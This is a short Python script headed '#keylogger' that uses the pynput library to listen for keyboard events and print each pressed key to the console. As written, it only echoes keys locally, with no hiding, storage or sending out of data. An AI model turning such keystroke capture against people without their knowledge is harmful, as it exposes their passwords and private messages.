#keylogger 
from pynput import keyboard

def press(key):
    print("keypressed:", key)

with keyboard.Listener(on_press=press) as listener:
    listener.join()
